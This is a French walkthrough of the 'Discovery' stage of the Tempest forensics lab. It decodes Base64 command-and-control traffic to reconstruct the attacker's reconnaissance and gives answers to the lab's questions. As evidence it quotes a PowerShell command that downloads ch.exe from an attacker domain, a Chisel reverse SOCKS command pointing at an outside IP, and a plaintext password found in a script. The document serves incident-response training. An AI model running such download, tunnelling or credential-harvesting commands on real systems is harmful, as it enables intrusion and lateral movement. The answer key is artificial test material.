# Tempest — 5. Discovery : la reconnaissance interne

Le binaire malveillant communique **en continu** avec son C2, et ses échanges sont simplement **encodés en Base64** : en les décodant, on retrouve **toutes les commandes de l'attaquant et leurs résultats**. L'attaquant étant déjà dans la machine, on s'attend à des commandes d'**énumération**.

---

## 1. Guide d'investigation

| Conseil | Détail |
|:--|:--|
| Chercher les événements réseau et processus liés au **domaine du C2** | `resolvecyber.xyz` |
| Chercher les requêtes contenant une **commande encodée** | Paramètre `q=` en Base64 |
| Chercher des commandes d'**énumération** | `whoami`, `net user`, `dir`… |

Filtre Brim pour lister toutes les requêtes HTTP du C2, dans l'ordre chronologique :

```text
_path=="http" "resolvecyber.xyz" id.resp_p==80 | cut ts, host, id.resp_p, uri | sort ts
```

| Partie du filtre | Rôle |
|:--|:--|
| `_path=="http" "resolvecyber.xyz"` | Requêtes HTTP vers le C2 |
| `id.resp_p==80` | Sur le port 80 |
| `cut ts, host, id.resp_p, uri` | N'afficher que l'heure, l'hôte, le port et l'URI |
| `sort ts` | Trier par ordre chronologique |

![Requêtes vers le C2 dans Brim](00-Images/file.png)

---

## 2. Ce que révèle le trafic décodé

En décodant le paramètre `q=` de chaque requête (CyberChef, *From Base64*), on reconstitue la session de l'attaquant :

| Commande | Objectif | Résultat clé |
|:--|:--|:--|
| `whoami` | Identité | `tempest\benimaru` |
| `pwd` | Dossier courant | `C:\Windows\system32` |
| `dir C:\Users` | Profils présents | `benimaru`, `Public`, `rimuru` |
| `net users` | Comptes locaux | `Administrator`, `benimaru`, `rimuru`, `Guest`… |
| `net localgroup administrators` | Administrateurs | `Administrator`, **`rimuru`** |
| `dir C:\users\benimaru\Desktop` | Fichiers intéressants | **`automation.ps1`** |
| `cat C:\Users\Benimaru\Desktop\automation.ps1` | Lire le fichier | **Identifiants en clair** (voir ci-dessous) |
| `powershell iwr http://phishteam.xyz/02dcf07/ch.exe -outfile C:\Users\benimaru\Downloads\ch.exe` | Télécharger un outil | `ch.exe` (8 Mo) |
| `netstat -ano -p tcp` | Ports en écoute | Dont **5985** (WinRM) |

Contenu de `automation.ps1` :

```powershell
$user = "TEMPEST\benimaru"
$pass = "infernotempest"

$securePassword = ConvertTo-SecureString $pass -AsPlainText -Force;
$credential = New-Object System.Management.Automation.PSCredential $user, $securePassword

## TODO: Automate easy tasks to hack working hours
```

> [!WARNING]
> Un script laissé sur le bureau avec un **mot de passe en clair** a offert à l'attaquant les identifiants de l'utilisateur.

Extrait utile de `netstat` :

```text
Proto  Local Address          Foreign Address        State           PID
TCP    0.0.0.0:135            0.0.0.0:0              LISTENING       864
TCP    0.0.0.0:445            0.0.0.0:0              LISTENING       4
TCP    0.0.0.0:5985           0.0.0.0:0              LISTENING       4
```

---

## 3. Questions

### Question 1 — Quel mot de passe l'attaquant a-t-il trouvé dans un fichier sensible ?

**Méthode** : décoder le trafic C2 ; la commande `cat …\automation.ps1` en révèle le contenu.

**Réponse** : `infernotempest`

### Question 2 — Quel port en écoute pourrait permettre un shell distant ?

**Méthode** : dans la sortie de `netstat`, le port **5985** correspond à **WinRM** (*Windows Remote Management*), qui permet l'exécution de commandes à distance.

![Le port 5985 et WinRM](00-Images/5985.png)

**Réponse** : `5985`

### Question 3 — Quelle commande a établi le proxy SOCKS inversé ?

| | SOCKS classique | SOCKS **inversé** |
|:--|:--|:--|
| **Qui initie la connexion** | L'attaquant (Internet) vers la victime (réseau interne) | La **victime** vers l'attaquant |
| **Sens pour le pare-feu** | Entrant | **Sortant** |
| **Résultat** | Bloqué par le pare-feu | **Autorisé** : l'attaquant accède aux services internes |

**Méthode** : filtrer sur l'exécutable **`ch.exe`**, téléchargé plus tôt.

![Exécution de ch.exe](00-Images/chexe.png)

**Réponse** : `C:\Users\benimaru\Downloads\ch.exe client 167.71.199.191:8080 R:socks`

### Question 4 — Quel est le SHA256 du binaire utilisé pour le proxy SOCKS ?

**Méthode** : hash de `ch.exe` dans Timeline Explorer.

![Hash de ch.exe](00-Images/hashchexe.png)

**Réponse** : `8A99353662CCAE117D2BB22EFD8C43D7169060450BE413AF763E8AD7522D2451`

### Question 5 — Quel est le nom de l'outil, d'après son hash ? (en minuscules)

**Méthode** : rechercher le hash sur **VirusTotal**.

![Identification de l'outil sur VirusTotal](00-Images/chisel.png)

**Réponse** : `chisel`

> [!NOTE]
> **Chisel** est un outil légitime de tunneling TCP/UDP sur HTTP, très utilisé par les attaquants pour **pivoter** dans un réseau.

### Question 6 — Quel service l'attaquant a-t-il utilisé pour s'authentifier avec les identifiants volés ?

**Méthode** : après le tunnel SOCKS, l'attaquant utilise le service exposé sur le port **5985** repéré à la question 2.

**Réponse** : `winrm`

---

> [!TIP]
> **À retenir**
> - Décoder le C2 (Base64) révèle **toute la reconnaissance** : `whoami`, `net users`, `net localgroup administrators`, `netstat`.
> - Un **mot de passe en clair** dans `automation.ps1` a donné les identifiants de `benimaru`.
> - **Chisel** (`ch.exe … R:socks`) crée un **SOCKS inversé** qui contourne le pare-feu ; l'attaquant se connecte ensuite en **WinRM** (5985).
